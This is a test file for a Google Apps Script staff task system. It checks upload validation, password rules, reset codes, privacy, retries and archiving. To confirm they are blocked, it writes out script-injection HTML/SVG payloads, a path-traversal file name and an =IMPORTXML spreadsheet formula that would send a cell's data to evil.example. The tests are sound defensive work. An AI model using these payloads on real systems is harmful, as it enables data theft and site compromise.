// Tests for the security, notification, reliability and data-growth fixes (phases 1-4).
// Run: node apps_script_tests/security_ops.js

const assert = require('assert');
const { createRuntime } = require('./gas_mock');

let passed = 0;
const failures = [];
function test(name, fn) {
  try {
    fn();
    passed++;
    console.log('  ok   ' + name);
  } catch (e) {
    failures.push(name);
    console.log('  FAIL ' + name + '\n       ' + (e.stack || e).toString().split('\n').slice(0, 4).join('\n       '));
  }
}

const rt = createRuntime({ quiet: true, ownerEmail: 'pentadbir.mdj@gmail.com' });
rt.mail.quota = 1000;
rt.clock.set('2026-12-14T02:00:00.000Z'); // Monday 10:00 Malaysia time
rt.run('setup()');
rt.run('seedDemo()');

const ok = (res) => {
  if (!res.ok) throw new Error('API error: ' + res.error);
  return res.data;
};
const err = (res) => {
  assert.strictEqual(res.ok, false, 'expected an error but got ok');
  return res.error;
};
const HOUR = 3600000;
const DAY = 24 * HOUR;
const login = (email, password) => ok(rt.call('auth.login', { email, password: password || 'Demo@1234' }));
const mailsTo = (to) => rt.mails.filter((m) => m.to === to);
const b64 = (bytes, text) => Buffer.concat([Buffer.from(bytes), Buffer.from(text || 'data')]).toString('base64');
const JPEG = [0xff, 0xd8, 0xff, 0xe0];
const PNG = [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a];

const admin = login('pentadbir.mdj@gmail.com', 'Admin@1234');
const ydp = login('ydp@demo.mdj');
const hou = login('ketua.jkp@demo.mdj');
let ahmad = login('ahmad@demo.mdj');
const siti = login('siti@demo.mdj');

// Demo addresses (@demo.mdj) are never e-mailed, so give the accounts used below real-looking ones.
const REAL = { ahmad: 'ahmad@contoh.my', siti: 'siti@contoh.my', hou: 'ketua.jkp@contoh.my', ydp: 'ydp@contoh.my' };
ok(rt.call('users.update', { id: ahmad.user.id, email: REAL.ahmad }, admin.token));
ok(rt.call('users.update', { id: siti.user.id, email: REAL.siti }, admin.token));
ok(rt.call('users.update', { id: hou.user.id, email: REAL.hou }, admin.token));
ok(rt.call('users.update', { id: ydp.user.id, email: REAL.ydp }, admin.token));

// ---------------------------------------------------------------- Phase 1

console.log('phase 1 - uploads');

test('non-image uploads are rejected (text, HTML, SVG, empty)', () => {
  const bad = [
    Buffer.from('hello world').toString('base64'),
    Buffer.from('<html><script>alert(1)</script></html>').toString('base64'),
    Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>').toString('base64'),
    Buffer.from('MZ\x90\x00 fake exe').toString('base64'),
  ];
  bad.forEach((base64) => {
    assert.match(err(rt.call('files.upload', { base64, mimeType: 'image/jpeg', name: 'a.jpg' }, ahmad.token)), /JPEG, PNG atau WebP/);
  });
  assert.match(err(rt.call('files.upload', { base64: '', mimeType: 'image/jpeg' }, ahmad.token)), /diperlukan|kosong/);
});

test('real JPEG/PNG/WebP accepted; type from bytes, server-chosen file name', () => {
  const before = rt.files.length;
  ok(rt.call('files.upload', { base64: b64(PNG), mimeType: 'text/html', name: '../../evil.html' }, ahmad.token));
  const png = rt.files[rt.files.length - 1];
  assert.strictEqual(png.blob.mime, 'image/png');
  assert.match(png.blob.name, /\.png$/);
  assert(!png.blob.name.includes('evil') && !png.blob.name.includes('/'), 'client file name must be ignored');
  ok(rt.call('files.upload', { base64: 'data:image/jpeg;base64,' + b64(JPEG) }, ahmad.token));
  assert.strictEqual(rt.files[rt.files.length - 1].blob.mime, 'image/jpeg');
  const webp = Buffer.concat([Buffer.from('RIFF'), Buffer.from([0, 0, 0, 0]), Buffer.from('WEBPVP8 ')]).toString('base64');
  ok(rt.call('files.upload', { base64: webp }, ahmad.token));
  assert.strictEqual(rt.files[rt.files.length - 1].blob.mime, 'image/webp');
  assert.strictEqual(rt.files.length, before + 3);
});

test('signed bytes (as real Apps Script returns them) are still recognised', () => {
  const signed = [-1, -40, -1, -32, 1, 2]; // FF D8 FF E0 as Java bytes
  assert.strictEqual(rt.run('imageType_(' + JSON.stringify(signed) + ').mime'), 'image/jpeg');
});

test('photos over 5 MB are rejected', () => {
  const big = Buffer.concat([Buffer.from(JPEG), Buffer.alloc(5 * 1024 * 1024 + 10)]).toString('base64');
  assert.match(err(rt.call('files.upload', { base64: big }, ahmad.token)), /5 MB/);
});

test('photo links must be ones this system produced', () => {
  assert.match(err(rt.call('users.update', { id: ahmad.user.id, photoUrl: 'https://evil.example/x.png' }, ahmad.token)), /Pautan gambar tidak sah/);
  assert.match(err(rt.call('users.update', { id: ahmad.user.id, photoUrl: 'javascript:alert(1)' }, ahmad.token)), /Pautan gambar tidak sah/);
  const url = ok(rt.call('files.upload', { base64: b64(JPEG) }, ahmad.token)).url;
  ok(rt.call('users.update', { id: ahmad.user.id, photoUrl: url }, ahmad.token));
  const task = ok(rt.call('tasks.list', { openOnly: true }, ahmad.token)).find((t) => !t.startAt || t.startAt <= new Date(rt.clock.now()).toISOString());
  assert.match(
    err(rt.call('reports.submit', { taskId: task.id, condition: 'baik', latitude: 2.94, longitude: 102.07, photos: [{ url: 'https://evil.example/p.jpg' }] }, ahmad.token)),
    /Pautan gambar tidak sah/
  );
  assert.match(
    err(rt.call('locationLogs.create', { latitude: 2.9, longitude: 102, status: 'x', activityTitle: 'x', photoUrl: 'http://evil' }, ahmad.token)),
    /Pautan gambar tidak sah/
  );
});

console.log('phase 1 - passwords');

test('password rules: 8+ characters, letters and digits, not a common password', () => {
  const create = (password) => rt.call('users.create', { email: 'baru' + Math.random() + '@contoh.my', name: 'Baru', role: 'officer', password }, admin.token);
  assert.match(err(create('Ab1')), /8 aksara/);
  assert.match(err(create('abcdefgh')), /huruf dan nombor/);
  assert.match(err(create('12345678')), /huruf dan nombor/);
  assert.match(err(create('password123')), /mudah diteka/);
  assert.match(err(create('Jelebu123')), /mudah diteka/);
  ok(create('Taman#Klawang7'));
  assert.match(err(rt.call('auth.register', { email: 'x1@contoh.my', name: 'X', password: 'abc123' })), /8 aksara/);
  assert.match(err(rt.call('auth.register', { email: 'zainal99@contoh.my', name: 'Z', password: 'zainal99x' })), /mudah diteka/);
});

test('admin password reset no longer exists', () => {
  assert.match(err(rt.call('users.resetPassword', { id: siti.user.id, newPassword: 'Baru@56789' }, admin.token)), /tidak dikenali/);
});

test('changing password keeps this device, signs out the others, e-mails a notice', () => {
  const second = login('ahmad@contoh.my');
  const sent = mailsTo(REAL.ahmad).length;
  ok(rt.call('auth.changePassword', { currentPassword: 'Demo@1234', newPassword: 'Klawang#Baru2026' }, ahmad.token));
  ok(rt.call('auth.me', {}, ahmad.token)); // this device still signed in
  assert.match(err(rt.call('auth.me', {}, second.token)), /Sesi tamat/);
  const notice = mailsTo(REAL.ahmad).slice(sent);
  assert.strictEqual(notice.length, 1);
  assert.match(notice[0].subject, /telah ditukar/);
  assert.match(err(rt.call('auth.changePassword', { currentPassword: 'Klawang#Baru2026', newPassword: 'Klawang#Baru2026' }, ahmad.token)), /berbeza/);
});

console.log('phase 1 - forgot password');

const lastCode = (to) => {
  const m = mailsTo(to).filter((x) => /Kod tetapan semula/.test(x.subject)).pop();
  return m && m.htmlBody.match(/>(\d{6})</)[1];
};

test('unknown e-mail gets the same answer and no e-mail', () => {
  const n = rt.mails.length;
  const res = ok(rt.call('auth.requestReset', { email: 'tiada@contoh.my' }));
  assert.deepStrictEqual(JSON.parse(JSON.stringify(res)), { sent: true, minutes: 15 });
  assert.strictEqual(rt.mails.length, n);
});

test('wrong code 5 times cancels the code', () => {
  ok(rt.call('auth.requestReset', { email: 'SITI@contoh.my ' }));
  const code = lastCode(REAL.siti);
  assert.match(code, /^\d{6}$/);
  const wrong = code === '000000' ? '111111' : '000000';
  for (let i = 0; i < 5; i++) {
    assert.match(err(rt.call('auth.confirmReset', { email: REAL.siti, code: wrong, newPassword: 'Pasar#Baru2026' })), /Kod tidak sah/);
  }
  assert.match(err(rt.call('auth.confirmReset', { email: REAL.siti, code, newPassword: 'Pasar#Baru2026' })), /Kod tidak sah/);
});

test('correct code resets the password once, signs out everywhere, clears lockout', () => {
  const oldSession = login(REAL.siti);
  for (let i = 0; i < 5; i++) err(rt.call('auth.login', { email: REAL.siti, password: 'salah' + i }));
  assert.match(err(rt.call('auth.login', { email: REAL.siti, password: 'Demo@1234' })), /Terlalu banyak/);

  ok(rt.call('auth.requestReset', { email: REAL.siti }));
  const code = lastCode(REAL.siti);
  assert.match(err(rt.call('auth.confirmReset', { email: REAL.siti, code, newPassword: 'pendek' })), /8 aksara/);
  ok(rt.call('auth.confirmReset', { email: REAL.siti, code, newPassword: 'Pasar#Baru2026' })); // weak attempt did not use up the code
  assert.match(err(rt.call('auth.me', {}, oldSession.token)), /Sesi tamat/);
  ok(rt.call('auth.login', { email: REAL.siti, password: 'Pasar#Baru2026' }));
  assert.match(err(rt.call('auth.confirmReset', { email: REAL.siti, code, newPassword: 'Pasar#Lagi2026' })), /Kod tidak sah/, 'code is single use');
  assert.match(mailsTo(REAL.siti).pop().subject, /telah ditukar/);
});

test('code expires after 15 minutes', () => {
  ok(rt.call('auth.requestReset', { email: REAL.hou }));
  const code = lastCode(REAL.hou);
  rt.clock.advance(16 * 60000);
  assert.match(err(rt.call('auth.confirmReset', { email: REAL.hou, code, newPassword: 'Taman#Baru2026' })), /Kod tidak sah/);
});

test('at most 3 codes per e-mail per hour', () => {
  const before = mailsTo(REAL.ydp).length;
  for (let i = 0; i < 5; i++) ok(rt.call('auth.requestReset', { email: REAL.ydp }));
  assert.strictEqual(mailsTo(REAL.ydp).length - before, 3);
});

console.log('phase 1 - injection and privacy');

test('formula-like text is stored as plain text and read back unchanged', () => {
  const evil = '=IMPORTXML("https://evil.example/?d="&A1,"//a")';
  ok(rt.call('auth.register', { email: 'formula@contoh.my', name: evil, phoneNumber: '+60123456789', password: 'Kuala#Klawang9' }));
  const sheet = rt.ss.getSheetByName('Pengguna');
  const header = sheet.data[0];
  const row = sheet.data.find((r) => r[header.indexOf('email')] === 'formula@contoh.my');
  assert.strictEqual(row[header.indexOf('name')], "'" + evil, 'cell must start with an apostrophe');
  assert.strictEqual(row[header.indexOf('phoneNumber')], "'+60123456789");
  const u = ok(rt.call('users.list', {}, admin.token)).find((x) => x.email === 'formula@contoh.my');
  assert.strictEqual(u.name, evil);
  assert.strictEqual(u.phoneNumber, '+60123456789');
});

test('officers do not see colleagues\' phone, e-mail or location; managers do', () => {
  ok(rt.call('users.update', { id: siti.user.id, phoneNumber: '0123456789' }, admin.token));
  ok(rt.call('users.updateLocation', { lastLocation: { latitude: 2.9, longitude: 102 } }, ahmad.token));
  const asOfficer = ok(rt.call('users.list', {}, ahmad.token));
  const sitiSeen = asOfficer.find((u) => u.id === siti.user.id);
  assert(sitiSeen && sitiSeen.name);
  ['phoneNumber', 'email', 'lastLocation'].forEach((k) => assert.strictEqual(sitiSeen[k], undefined, k + ' leaked'));
  const self = asOfficer.find((u) => u.id === ahmad.user.id);
  assert(self.email, 'own record keeps e-mail');
  const asHou = ok(rt.call('users.list', {}, hou.token)).find((u) => u.id === siti.user.id);
  assert.strictEqual(asHou.phoneNumber, '0123456789');
  assert.strictEqual(ok(rt.call('users.get', { id: siti.user.id }, ahmad.token)).phoneNumber, undefined);
});

// ---------------------------------------------------------------- Phase 2

console.log('phase 2 - e-mail + in-app notifications');

let directive;
test('YDP directive: officer gets an in-app notice AND an e-mail', () => {
  const before = mailsTo(REAL.ahmad).length;
  directive = ok(rt.call('tasks.create', { title: 'Periksa <b>longkang</b>', assignedTo: ahmad.user.id, dueDate: new Date(rt.clock.now() + 2 * DAY).toISOString() }, ydp.token));
  const mail = mailsTo(REAL.ahmad).slice(before);
  assert.strictEqual(mail.length, 1);
  assert.match(mail[0].subject, /Arahan Khas YDP/);
  assert(mail[0].htmlBody.includes('&lt;b&gt;longkang'), 'task title must be escaped in the e-mail');
  const inApp = ok(rt.call('notifications.list', {}, ahmad.token));
  assert(inApp.some((n) => n.relatedId === directive.id));
});

test('reassign, reschedule and cancel e-mail the officers involved', () => {
  const a = mailsTo(REAL.ahmad).length;
  const s = mailsTo(REAL.siti).length;
  ok(rt.call('tasks.reassign', { id: directive.id, assignedTo: siti.user.id, reason: 'Cuti' }, hou.token));
  assert.strictEqual(mailsTo(REAL.siti).length - s, 1);
  assert.strictEqual(mailsTo(REAL.ahmad).length - a, 1);
  ok(rt.call('tasks.reschedule', { id: directive.id, dueDate: new Date(rt.clock.now() + 3 * DAY).toISOString(), reason: 'Hujan' }, hou.token));
  ok(rt.call('tasks.cancel', { id: directive.id, reason: 'Tidak perlu' }, hou.token));
  assert.strictEqual(mailsTo(REAL.siti).length - s, 3);
});

test('demo accounts are never e-mailed', () => {
  const rahim = login('rahim@demo.mdj');
  const before = rt.mails.length;
  ok(rt.call('tasks.create', { title: 'Demo', assignedTo: rahim.user.id, dueDate: new Date(rt.clock.now() + DAY).toISOString() }, ydp.token));
  assert.strictEqual(rt.mails.length, before);
});

test('when the daily quota is nearly used up, notices stop but reset codes still go', () => {
  rt.mail.quota = rt.mails.length + 5; // 5 left, below the reserve of 10
  const before = rt.mails.length;
  ok(rt.call('tasks.create', { title: 'Kuota', assignedTo: ahmad.user.id, dueDate: new Date(rt.clock.now() + DAY).toISOString() }, ydp.token));
  assert.strictEqual(rt.mails.length, before, 'ordinary notice held back');
  assert(ok(rt.call('notifications.list', {}, ahmad.token)).some((n) => /Kuota/.test(n.body)), 'in-app notice still created');
  rt.clock.advance(HOUR + 60000); // new hour for the reset rate limit
  ok(rt.call('auth.requestReset', { email: REAL.ahmad }));
  assert.strictEqual(rt.mails.length, before + 1, 'critical e-mail still sent');
  rt.mail.quota = 100000;
});

test('07:00 digest: one e-mail per officer with today\'s tasks, once a day', () => {
  // Tuesday 15 Dec 07:05 Malaysia time
  rt.clock.set('2026-12-14T23:05:00.000Z');
  const before = rt.mails.length;
  const res = rt.run('runSweep_()');
  const digests = rt.mails.slice(before).filter((m) => /Tugasan hari ini/.test(m.subject));
  assert(digests.length >= 1, 'expected digest e-mails');
  assert.strictEqual(new Set(digests.map((m) => m.to)).size, digests.length, 'one per officer');
  assert(digests.every((m) => !/@demo\.mdj$/.test(m.to)));
  assert.strictEqual(res.daily, digests.length);
  const again = rt.mails.length;
  rt.clock.advance(15 * 60000);
  rt.run('runSweep_()');
  assert.strictEqual(rt.mails.filter((m, i) => i >= again && /Tugasan hari ini/.test(m.subject)).length, 0, 'not twice in one day');
});

test('newly late tasks: officer gets one summary e-mail per sweep', () => {
  const t1 = ok(rt.call('tasks.create', { title: 'Lewat A', assignedTo: ahmad.user.id, dueDate: new Date(rt.clock.now() + 60000).toISOString() }, hou.token));
  const t2 = ok(rt.call('tasks.create', { title: 'Lewat B', assignedTo: ahmad.user.id, dueDate: new Date(rt.clock.now() + 60000).toISOString() }, hou.token));
  rt.clock.advance(5 * 60000);
  const before = mailsTo(REAL.ahmad).length;
  rt.run('runSweep_()');
  const late = mailsTo(REAL.ahmad).slice(before).filter((m) => /LEWAT/.test(m.subject));
  assert.strictEqual(late.length, 1);
  assert(late[0].htmlBody.includes('Lewat A') && late[0].htmlBody.includes('Lewat B'));
  [t1, t2].forEach((t) => assert.strictEqual(ok(rt.call('tasks.get', { id: t.id }, hou.token)).task.status, 'late'));
});

// ---------------------------------------------------------------- Phase 3

console.log('phase 3 - retries, idempotency, failure alerts');

test('the same requestId does not create a second issue', () => {
  const count = () => ok(rt.call('issues.list', {}, admin.token)).length;
  const before = count();
  const send = (token) => {
    rt.resetRequest();
    return rt.context.doPost({ postData: { contents: JSON.stringify({ action: 'issues.create', token, requestId: 'req-1234abcd', params: { title: 'Lampu rosak' } }) } });
  };
  const first = JSON.parse(send(ahmad.token).content);
  const retry = JSON.parse(send(ahmad.token).content);
  assert.strictEqual(retry.data.id, first.data.id);
  assert.strictEqual(retry.replayed, true);
  assert.strictEqual(count(), before + 1);
  const otherUser = JSON.parse(send(hou.token).content);
  assert.notStrictEqual(otherUser.data.id, first.data.id, 'requestIds are per user');
  assert.strictEqual(count(), before + 2);
});

test('logins are never replayed from the cache', () => {
  const call = () => {
    rt.resetRequest();
    return JSON.parse(rt.context.doPost({ postData: { contents: JSON.stringify({ action: 'auth.login', requestId: 'req-login-1', params: { email: REAL.siti, password: 'Pasar#Baru2026' } }) } }).content);
  };
  const a = call();
  const b = call();
  assert(a.ok && b.ok);
  assert.notStrictEqual(a.data.token, b.data.token);
  assert(!b.replayed);
});

test('a failing sweep e-mails the admins, at most once per 6 hours', () => {
  rt.run('var __realSweep = runSweep_; runSweep_ = function () { throw new Error("Ujian kegagalan"); };');
  try {
    rt.clock.advance(10 * 60000);
    const before = rt.mails.length;
    assert.throws(() => rt.run('sweepTrigger()'), /Ujian kegagalan/);
    const alerts = rt.mails.slice(before).filter((m) => /AMARAN/.test(m.subject));
    assert(alerts.some((m) => m.to === 'pentadbir.mdj@gmail.com'));
    assert(alerts[0].htmlBody.includes('Ujian kegagalan'));
    rt.clock.advance(10 * 60000);
    const again = rt.mails.length;
    assert.throws(() => rt.run('sweepTrigger()'));
    assert.strictEqual(rt.mails.slice(again).filter((m) => /AMARAN/.test(m.subject)).length, 0);
  } finally {
    rt.run('runSweep_ = __realSweep;');
  }
});

// ---------------------------------------------------------------- Phase 4

console.log('phase 4 - archive and batched writes');

test('mark all read updates every unread notice in one go, others untouched', () => {
  const ids = [];
  for (let i = 0; i < 6; i++) ids.push(rt.run(`notify_(${JSON.stringify(siti.user.id)}, 'T${i}', 'B', 'announcement', null).id`));
  const ahmadUnreadBefore = ok(rt.call('notifications.list', { limit: 500 }, ahmad.token)).filter((n) => !n.isRead).length;
  const rowsBefore = rt.ss.getSheetByName('Notifikasi').getLastRow();
  const sitiToken = login(REAL.siti, 'Pasar#Baru2026').token;
  ok(rt.call('notifications.markAllRead', {}, sitiToken));
  const mine = ok(rt.call('notifications.list', { limit: 500 }, sitiToken));
  assert(mine.every((n) => n.isRead && n.readAt));
  assert.strictEqual(ok(rt.call('notifications.list', { limit: 500 }, ahmad.token)).filter((n) => !n.isRead).length, ahmadUnreadBefore);
  assert.strictEqual(rt.ss.getSheetByName('Notifikasi').getLastRow(), rowsBefore, 'no rows added or lost');
});

test('rows older than 90 days move to the yearly archive; recent rows stay', () => {
  const now = rt.clock.now();
  const old = new Date(now - 100 * DAY).toISOString();
  rt.run(`db_('locationLogs').insertMany([
    { id: 'OLDLOG1', userId: 'u1', timestamp: '${old}', latitude: 1, longitude: 2, status: 'x', activityTitle: '=SUM(1)', createdAt: '${old}' },
    { id: 'OLDLOG2', userId: 'u1', timestamp: '${old}', latitude: 1, longitude: 2, status: 'x', activityTitle: 'b', createdAt: '${old}' },
  ]); db_('notifications').insert({ id: 'OLDNOTE1', userId: 'u1', title: 't', body: 'b', createdAt: '${old}' });`);
  const recentNotes = rt.ss.getSheetByName('Notifikasi').getLastRow() - 2; // minus header and the old one
  const moved = rt.run('archiveOldRows_()');
  assert.deepStrictEqual(JSON.parse(JSON.stringify(moved)), { locationLogs: 2, notifications: 1 });

  const archive = Object.values(rt.spreadsheets).find((s) => /Arkib 2026/.test(s.getName()));
  assert(archive, 'archive spreadsheet created');
  const logs = archive.getSheetByName('LogLokasi');
  assert.strictEqual(logs.getLastRow(), 3);
  assert.strictEqual(logs.data[0][0], 'id');
  const titleCol = logs.data[0].indexOf('activityTitle');
  assert.strictEqual(logs.data.find((r) => r[0] === 'OLDLOG1')[titleCol], "'=SUM(1)", 'formula guard kept in archive');

  const live = rt.ss.getSheetByName('LogLokasi');
  assert(!live.data.some((r) => r[0] === 'OLDLOG1'));
  assert.strictEqual(rt.ss.getSheetByName('Notifikasi').getLastRow() - 1, recentNotes, 'recent notifications kept');
  assert(ok(rt.call('notifications.list', { limit: 500 }, ahmad.token)).length > 0, 'API still reads the tab');

  assert.deepStrictEqual(JSON.parse(JSON.stringify(rt.run('archiveOldRows_()'))), { locationLogs: 0, notifications: 0 });
  assert.strictEqual(logs.getLastRow(), 3, 'no duplicates on re-run');
});

test('archive runs by itself once a day at 02:00 and owner can run it by hand', () => {
  rt.clock.set('2026-12-15T18:10:00.000Z'); // Wed 02:10 Malaysia time
  const res = rt.run('runSweep_()');
  assert(res.daily && 'locationLogs' in res.daily, 'daily maintenance ran');
  assert.strictEqual(rt.run('runSweep_()').daily, null, 'only once per day');
  rt.run('archiveNow()');
  rt.session.activeEmail = '';
  try {
    assert.throws(() => rt.run('archiveNow()'), /pemilik skrip/);
    assert.throws(() => rt.run('sendDigestNow()'), /pemilik skrip/);
  } finally {
    delete rt.session.activeEmail;
  }
});

test('setup() gives the first admin a random one-time password, not a fixed one', () => {
  const fresh = createRuntime({ quiet: true, ownerEmail: 'pentadbir.mdj@gmail.com', randomAdminPassword: true });
  const seen = new Set();
  for (let i = 0; i < 50; i++) {
    const pw = fresh.run('newAdminPassword_()');
    assert.match(pw, /^[A-HJKMNP-Za-hjkmnp-z2-9]{10}$/);
    assert(/[A-Za-z]/.test(pw) && /[0-9]/.test(pw), 'letters and digits: ' + pw);
    seen.add(pw);
  }
  assert(seen.size > 45, 'passwords repeat');
  fresh.run('setup()');
  const res = fresh.call('auth.login', { email: 'pentadbir.mdj@gmail.com', password: 'Admin@1234' });
  assert.strictEqual(res.ok, false, 'old fixed password must not work');
  assert.strictEqual(fresh.run("db_('users').find((u) => u.role === ROLES.ADMIN).mustChangePassword"), true);
});

test('clearTestData() wipes test data but keeps settings and the owner admin', () => {
  const adminToken = login('pentadbir.mdj@gmail.com', 'Admin@1234').token;
  const ydpToken = ydp.token;
  ok(rt.call('tasks.list', {}, adminToken)); // cached session works before the wipe
  ok(rt.call('settings.update', { reminderHoursBefore: 3 }, adminToken));
  const photoFolderId = rt.props.PHOTO_FOLDER_ID;
  const archiveIds = Object.keys(rt.props).filter((k) => k.indexOf('ARCHIVE_ID_') === 0).map((k) => rt.props[k]);
  assert(photoFolderId && archiveIds.length, 'fixture should have photos and an archive');

  rt.session.activeEmail = '';
  try {
    assert.throws(() => rt.run('clearTestData()'), /pemilik skrip/);
  } finally {
    delete rt.session.activeEmail;
  }
  assert(rt.ss.getSheetByName('Tugasan').getLastRow() > 1, 'anonymous call must not delete anything');

  rt.run('clearTestData()');
  ['Sesi', 'Jabatan', 'Lokasi', 'Jadual', 'Tugasan', 'Laporan', 'Isu', 'LogPerubahan', 'Notifikasi', 'Kehadiran', 'LogLokasi'].forEach((tab) => {
    const rows = rt.run(`ss_().getSheetByName('${tab}').getRange(1, 1, Math.max(1, ss_().getSheetByName('${tab}').getLastRow()), 1).getValues().slice(1).filter((r) => r[0] !== '').length`);
    assert.strictEqual(rows, 0, tab + ' should be empty');
  });
  const users = rt.run("db_('users').all()");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(users.map((u) => u.email))), ['pentadbir.mdj@gmail.com']);
  assert.strictEqual(rt.run('getSettings_().reminderHoursBefore'), 3, 'changed settings kept');

  assert.match(err(rt.call('tasks.list', {}, adminToken)), /Sesi tamat/, 'cached admin session must end');
  assert.match(err(rt.call('tasks.list', {}, ydpToken)), /Sesi tamat|tidak aktif/);
  ok(rt.call('tasks.list', {}, login('pentadbir.mdj@gmail.com', 'Admin@1234').token));

  assert.strictEqual(rt.props.PHOTO_FOLDER_ID, undefined);
  assert.strictEqual(rt.run(`DriveApp.getFolderById('${photoFolderId}').trashed`), true);
  archiveIds.forEach((id) => assert.strictEqual(rt.spreadsheets[id].trashed, true));
  assert(!Object.keys(rt.props).some((k) => k.indexOf('ARCHIVE_ID_') === 0));

  rt.run('runSweep_()');
  assert.strictEqual(rt.run("db_('tasks').all().length"), 0, 'no schedules left to generate tasks');
});

test('clearTestData() creates a fresh admin when the owner had none', () => {
  const fresh = createRuntime({ quiet: true, ownerEmail: 'sistem.mdj@gmail.com' });
  fresh.run('setup()');
  fresh.run("db_('users').update(db_('users').find((u) => u.role === ROLES.ADMIN).id, { email: 'pembangun@contoh.my' })");
  fresh.run('clearTestData()');
  const users = fresh.run("db_('users').all()");
  assert.strictEqual(users.length, 1);
  assert.strictEqual(users[0].email, 'sistem.mdj@gmail.com');
  assert.strictEqual(users[0].mustChangePassword, true);
});

console.log('\n' + passed + ' passed, ' + failures.length + ' failed');
process.exit(failures.length ? 1 : 0);
